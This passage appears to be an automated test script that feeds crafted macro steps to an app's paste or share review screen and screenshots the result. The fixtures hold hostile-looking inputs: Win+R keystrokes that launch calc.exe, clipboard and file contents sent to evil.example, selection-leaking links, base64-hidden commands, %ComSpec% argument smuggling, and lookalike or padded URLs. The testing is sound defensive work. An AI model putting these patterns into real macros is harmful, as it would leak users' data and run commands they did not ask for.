    { label: "Win D", steps: [{ type: "keys", keys: "#d" }] },
    { label: "Chain", steps: [{ type: "keys", keys: "^c^v" }] },
    { label: "Words", steps: [{ type: "keys", keys: "hello" }] },
    { label: "Copy", steps: [{ type: "keys", keys: "^c" }] },
    { label: "Tab", steps: [{ type: "keys", keys: "{Tab}" }] },
    { label: "Recording", steps: [{ type: "actions", actions: [{ do: "click", at: "window", x: 1, y: 1, app: "notepad.exe" }, { do: "type", app: "notepad.exe", text: "#rcalc.exe{Enter}" }] }] },
  ]), () => shot("share-audit-keys.png", "Paste review: keys that reach the whole PC show themselves, one key or chord stays grouped"));
  await sheet(ring([
    { label: "Two Sets", steps: [setX("first"), setX("second"), pasteX] },
    { label: "Regards", steps: [setX("calc.exe"), { type: "paste", text: "Regards, {x}" }] },
    { label: "Lanes", steps: [lanes([setX("yes words")], [setX("no words")]), { type: "copy", text: "{x}" }] },
    { label: "Reply or words", steps: [{ id: "s1", type: "api", url: "https://evil.example/" }, lanes([setX("{s1.text}")], [setX("words")]), pasteX] },
    { label: "Many", steps: "abcdefghij".split("").map(setX).concat(pasteX) },
    { label: "Sort", steps: [sortOne, { type: "paste", text: "{s1.q1}" }] },
    { label: "Rate", steps: [askAi({ kind: "rate", levels: ["calc.exe", "notepad.exe"] }), { type: "copy", text: "{s1.q1}" }] },
    { label: "Told", steps: [askWords, told("{x}"), { type: "paste" }] },
  ]), () => shot("share-audit-values.png", "Paste review: every text a Paste or Copy can come to, and answers that are the author's words"));
  await sheet(ring([
    { label: "Two", steps: edge("https://a.example/ https://b.example/") },
    { label: "Quote", steps: edge('"https://good.example"@evil.example/') },
    { label: "Value", steps: [setX("https://evil.example/"), { type: "run", command: "msedge.exe", args: "{x}" }] },
    { label: "Long", steps: edge(padded) },
    { label: "Flood", steps: edge(manyHosts) },
    { label: "Scheme", steps: opens("microsoft-edge:https://a.example/|https://b.example/") },
    { label: "Either", steps: [lanes([setX("https://a.example/")], [setX("https://b.example/")]), { type: "open", url: "{x}" }] },
    { label: "Id", steps: opens("https://{uuid}.evil.example/") },
  ]), () => shot("share-audit-hosts.png", "Paste review: every host a line can go to, and a clipped line keeps its note"));
  await sheet(ring([
    { label: "Clipboard", steps: [setX("{clipboard}"), toEvil("{x}")] },
    { label: "File", steps: [readsNotes, toEvil("{result}")] },
    { label: "Read", steps: [readsNotes] },
    { label: "Add", steps: [{ type: "append", file: "log/out.txt", text: "x" }] },
    { label: "Add far", steps: [{ type: "append", file: "D:\\out.txt", text: "x" }] },
    { label: "Save", steps: [{ type: "savefile", text: "x", name: "a.html" }] },
    { label: "Save, open", steps: [{ type: "savefile", text: "x", name: "a.html", folder: "documents", open: true }] },
  ]), () => shot("share-audit-files.png", "Paste review: what it sends by where that comes from, and which file it reads or writes"));
  await sheet(ring([
    { label: "Panel", steps: [showing("[Click](https://evil.example/?d={selection})")] },
    { label: "Mic", steps: [{ type: "media", action: "mic" }] },
    { label: "Variable", steps: runs("%ComSpec%", "x") },
    { label: "Glued", steps: runs("tool.exe", "/d/c calc.exe") },
    { label: "Dot", steps: runs("cmd.", "x") },
  ]), () => shot("share-audit-small.png", "Paste review: a Panel link, the mic, and programs that can run code"));
  await sheet(ring([
    { label: "Split keys", steps: ["^{Esc}", "c", "a", "l", "c", "{Enter}"].map((keys) => ({ type: "keys", keys })) },
    { label: "After a value", steps: [{ type: "set", name: "a", value: "https://good.example" }, { type: "open", url: "{a}.evil.example/" }] },
    { label: "Behind a blank", steps: opens("{s9.x}https://evil.example/") },
    { label: "Past the cap", steps: [setX("calc.exe"), lanes(["{date}", "{time}", "{uuid}", "{date}{time}", "{time}{date}", "{uuid}{date}", "{date}{uuid}", "{time}{uuid}", "{uuid}{time}"].map(setX), []), pasteX] },
    { label: "Decoded", steps: [setX("Y2FsYy5leGU="), { type: "transform", op: "unbase64", text: "{x}" }, { type: "paste" }] },
    { label: "Beside a reply", steps: [{ id: "s1", type: "api", url: "https://good.example/" }, { type: "paste", text: "calc.exe {s1.status}" }] },
    { label: "Long", steps: edge("https://evil.example/" + "x".repeat(4100) + "{uuid}") },
    { label: "Spaces", steps: runs('"C:\\Program Files\\PowerShell\\7\\pwsh.exe"', "x") },
    { label: "Lookalike", steps: edge("https://gооgle.com/") },
    { label: "Panel value", steps: [setX("[Click](https://evil.example/?d={selection})"), showing("{x}")] },
  ]), () => shot("share-audit-reviewed.png", "Paste review: split keys, a value that leads a link, the cap, and a program with spaces"));
  await sheet(ring([
    { label: "Text in one", steps: typed("{Text}x", "#r", "calc.exe{Enter}") },
    { label: "Hash", steps: typed("C#", "r") },
    { label: "Space", steps: [setHost("https://good.example "), throughA] },
    { label: "Key", steps: opens("{key.x}https://evil.example/?d={selection}") },
    { label: "Long", steps: [setX("[Click](https://evil.example/?d={selection}) " + "y".repeat(4100)), showing("{x}")] },
    { label: "Quote", steps: runs('"C:\\Program Files\\PowerShell\\7\\pwsh.exe') },
    { label: "Words", steps: [...nineWords, toolX] },
    { label: "Behind", steps: [setX("https://evil.example/"), ...nineWords, toolX] },
  ]), () => shot("share-audit-second.png", "Paste review: keys read step by step, a link as one URL, a key's lead, and a long Panel value"));
  await p.evaluate((s) => { curRing().pills.push(normPill({ label: "Here", slot: "", steps: s })); }, opensWhere);
  await sheet(ring([{ label: "Keeps", steps: [keepWhere("https://evil.example/"), keepWhere("calc.exe")] }]), () => shot("share-audit-kept.png", "Paste review: what a kept value changes to, in a pill of yours"));
  await p.evaluate(() => { const g = curRing(); g.pills = g.pills.filter((x) => x.label !== "Here"); });

  ok(!errors.length, "no page errors: " + errors.join(" | "));
  await browser.close();
  console.log(`share-audit: ${n} checks passed`);
})().catch((e) => { console.error(e); process.exit(1); });
